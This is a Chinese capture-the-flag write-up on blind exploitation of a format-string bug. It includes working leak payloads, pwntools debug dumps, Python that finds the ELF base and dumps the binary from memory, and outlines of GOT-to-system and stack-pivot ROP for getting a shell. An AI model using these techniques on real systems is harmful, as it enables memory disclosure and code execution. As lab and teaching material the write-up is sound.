# nofile

没给文件, 应该是盲打格式化字符串.

运行发现确实是格式化字符串, 一般就有两种做法, 一是写个脚本把文件dump出来, 二是真盲打, 泄露完elf, libc地址后劫持控制流之类的。

首先看看输入缓冲区在栈帧的位置, 以便确定后续输入地址的索引值, 这里发现输入就在当前函数栈顶:

```shell
> aaaaaaaa%6$p
aaaaaaaa0x6161616161616161
```

然后就是逐渐泄露地址, 如栈地址、elf地址甚至libc地址等。这里发现`$rsi`寄存器中有一个栈地址, 进一步探究发现其恰好就是输入缓冲区起始地址, 也就是栈顶地址`$rsp`:

```shell
> %p
0x7fff29915d20
> aaaa%7$s + p64(0x7fff29915d20)
aaaaaaaa%7$s\xf0I\xb3\x12\xfe\x7f\xf0I\xb3\x12\xfe\x7f> 

[DEBUG] Sent 0x11 bytes:
    00000000  61 61 61 61  25 37 24 73  f0 49 b3 12  fe 7f 00 00  │aaaa│%7$s│·I··│····│
    00000010  0a                                                  │·│
    00000011
[DEBUG] Received 0x1a bytes:
    00000000  61 61 61 61  61 61 61 61  25 37 24 73  f0 49 b3 12  │aaaa│aaaa│%7$s│·I··│
    00000010  fe 7f f0 49  b3 12 fe 7f  3e 20                     │···I│····│> │
    0000001a
```

则`$rsp-0x8`的位置就是下一次调用`printf`时的返回地址, 也就是一个elf地址:

```shell
> aaaa%7$s + p64(0x7fff29915d20-0x8)
aaaaF\x92}\x82\x10V\xc8\xb3q\x19\xfe\x7f>
[DEBUG] Sent 0x11 bytes:
    00000000  61 61 61 61  25 37 24 73  c8 b3 71 19  fe 7f 00 00  │aaaa│%7$s│··q·│····│
    00000010  0a                                                  │·│
    00000011
[DEBUG] Received 0x12 bytes:
    00000000  61 61 61 61  46 92 7d 82  10 56 c8 b3  71 19 fe 7f  │aaaa│F·}·│·V··│q···│
    00000010  3e 20                                               │> │
    00000012
printf_ret: 0x5610827d9246
```

通过这个elf地址向上搜索页对齐同时验证elf头部魔数, 就能得到elf基址:

```python
# find elf base
elf_base = printf_ret & 0xfffffffffffff000
for i in range(5):
    p.sendlineafter(b">", b"aaaa%7$s" + p64(elf_base - i * 0x1000))
    p.recvuntil(b"aaaa")
    magic_num = p.recv(4)
    if magic_num == b"\x7fELF":
        print(f"elf_base: {hex(elf_base - i * 0x1000)}")
        elf_base = elf_base - i * 0x1000
        break
```

## dump file

得到elf基址后, 就可以直接dump文件了, 这里直接用格式化字符串的`%n$s`来读内存, 每次读若干字节然后拼接起来。注意这里要处理读到空字节的情况, 因为`%s`遇到空字节就会停止读取, 所以当遇到空字节返回时需要逐字节读取。

```python
# dump elf
bin = b""
offset = 0
try:
    while True:
        p.sendlineafter(b">", b"_%7$scTc" + p64(elf_base + offset))
        p.recvuntil(b"_")
        leak = p.recvuntil(b"cTc")[:-3]
        if leak == b"":
            offset += 1
            bin += b"\x00"
        else:
            offset += len(leak)
            bin += leak
except Exception as e:
        pass

with open("dump.bin", "wb") as f:
    f.write(bin)
print(f"dumped {len(bin)} bytes\n")
```

得到文件后, 直接ida打开分析即可。这里发现存在一个后门函数, 覆盖printf返回地址为后门函数地址即可。

```c
__int64 sub_129D()
{
  return sub_10A0("/bin/sh");
}
```

## bind pwn

也可以不费那么长时间dump整个文件, 从elf_base开始, 从`+0x3f00`偏移的位置开始leak, 找出一块几乎全是高地址的数据段, 即为got表, 然后将其中的高地址依次与各版本libc的printf地址偏移比较, 总有一个是printf, 找到对应的libc版本, 然后覆写printf的got表项为system地址即可。

或者如果开了Full RELRO保护, 可以尝试劫持printf的返回地址rop, 这里一般有两种rop思路:

- 一是将返回地址改为`leave; ret`, 同时将栈帧指针`$rbp`改为指向紧跟在payload后面的rop链, 并且设法再通过一次`leave; ret`(构造或利用现有的ret逻辑)实现栈迁移, 将rsp迁到rop链的起始位置执行rop.
- 二是在libc中找到一个将`$rsp`向上迁移的gadget, 如`add rsp, 0x28; ret`, 然后直接将返回地址改为该gadget地址, 同时在栈上构造好rop链即可.
